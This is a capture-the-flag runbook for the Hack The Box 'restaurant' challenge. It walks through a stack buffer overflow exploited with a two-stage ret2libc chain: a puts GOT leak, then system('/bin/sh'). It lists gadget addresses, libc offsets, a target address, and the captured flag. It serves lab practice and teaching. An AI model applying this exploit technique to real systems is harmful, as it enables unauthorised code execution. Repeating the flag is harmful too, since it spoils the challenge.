# Restaurant — RUNBOOK.md
# HTB Easy pwn — Stack Buffer Overflow → ret2libc → shell

**Target:** `154.57.164.81:37726`
**Binary:** `restaurant` (non-PIE, NX, no canary, Full RELRO, not stripped)
**Provided libc:** `libc.so.6`
**Flag:** `HTB{r3turn_2_th3_r3st4ur4nt!}`
**Status:** SOLVED — shell as `ctf`, flag captured

---

## 1. Situation

A small restaurant ordering binary (`restaurant`). The `fill` function reads 0x400 bytes into a 32-byte stack buffer, then calls `printf("Enjoy your %s\n", buf)` and returns — giving a stack buffer overflow with a fixed format string (no format-string bug). Non-PIE + Full RELRO + NX: leak libc via the GOT, then ret2libc `system("/bin/sh")`.

---

## 2. Setup (local reproduction)

```bash
# challenge files (zip password: hackthebox)
mkdir -p ~/htb-restaurant && cd ~/htb-restaurant
unzip restaurant.zip            # gives: restaurant  libc.so.6
chmod +x restaurant

# quick sanity: binary is not PIE, NX on, no canary
file restaurant
checksec --file=restaurant
```

Exploit (Python 3, no pwntools needed):

```bash
python3 solve.py local         # local run (needs ./restaurant in the same dir)
python3 solve.py remote        # default: 154.57.164.81:37726
```

`solve.py` drops an interactive shell after `id` — type commands there. For a
non-interactive capture it sends `id` and a few `cat /flag*` and prints the output.

---

## 3. Quick checks (confirm the primitive)

```bash
objdump -d restaurant | sed -n '/<fill>:/,/ret/p'
# look for:  read(0, [rbp-0x20], 0x400)   <- 0x400 into a 32-byte buffer
#            printf("Enjoy your %s\n", ...)  <- fixed format

# offset to return address = 40 bytes
# gadgets:
ROPgadget --binary=restaurant | grep -E 'pop rdi|ret$'
#   0x4010a3 : pop rdi ; ret
#   0x400eec : ret
# PLT/GOT:
objdump -d restaurant | grep -E 'puts@plt|puts@got'  # 0x400650 / 0x601fa8
```

Provided libc offsets: `puts`=0x80aa0, `system`=0x4f550, `/bin/sh`=0x1b3e1a.

---

## 4. Exploit steps

1. **Stage 1 (leak):** send `1` (menu → fill), then a payload:
   `40×'A' + pop_rdi(0x4010a3) + puts_got(0x601fa8) + puts_plt(0x400650) + fill(0x400e4a)`
   - `fill` overflows, calls `puts(puts@got)` printing the resolved `puts` address (6 bytes ending `0x7f`), then `ret`s back into `fill`.
2. **Parse the leak:** the 6 bytes ending in `0x7f` right after `"Enjoy your " + 40×'A' + "\xa3\x10@"` (coalesced in the pipe). `libc_base = puts_leak - 0x80aa0`.
3. **Stage 2 (shell):** send `1`, then:
   `40×'A' + ret(0x400eec) + pop_rdi(0x4010a3) + binsh + system`
   - the leading `ret` fixes 16-byte stack alignment for `system`'s `movaps` (without it the process SIGSEGVs; the stack base is page-aligned so this is deterministic locally/remotely).
4. You land on a shell (`ctf`, uid 999). Read the flag.

Flag path on the remote box is whatever the service serves; the shell lets you locate it (`ls`, `cat /flag*`, etc.).

---

## 5. Troubleshooting

| Symptom | Cause | Fix |
|---|---|---|
| Leak bytes look like garbage / wrong value | The `puts` output coalesces with the `Enjoy your` line | Scan the pipe for the 6 bytes ending in `0x7f` (handled by `read_leak_after`) |
| Stage 2 prints `Enjoy your...` but no shell, process exits (`-11`) | Stack misalignment into `system` | Keep the leading `ret` gadget (`align=True`) |
| `BrokenPipe` after sending `id` | Process already dead (bad alignment or wrong libc offsets) | Confirm libc offsets match the *provided* libc (remote) vs host libc (local) |
| Local run crashes on `LD_PRELOAD` of provided libc | Provided libc won't preload on the host kernel | Run local with host libc offsets (script selects per target); use remote for the real libc offsets |

---

## 6. Cleanup

The exploit only uses a throwaway connection; nothing is persisted on the target. Kill any leftover local process with `pkill -f restaurant` if spawned interactively.

---

## 7. Lessons

- Overflow first, then determine which protection you must bypass (here: NX → ROP/ret2libc; Full RELRO → leak GOT rather than overwrite it).
- Always verify a ROP chain with a **live shell** and the correct libc — alignment bugs and wrong offsets look like "no shell".
- Re-entering a function (`fill`) is a clean way to do multi-stage leaks + ret2libc on one connection.

**Flag:** `HTB{r3turn_2_th3_r3st4ur4nt!}`
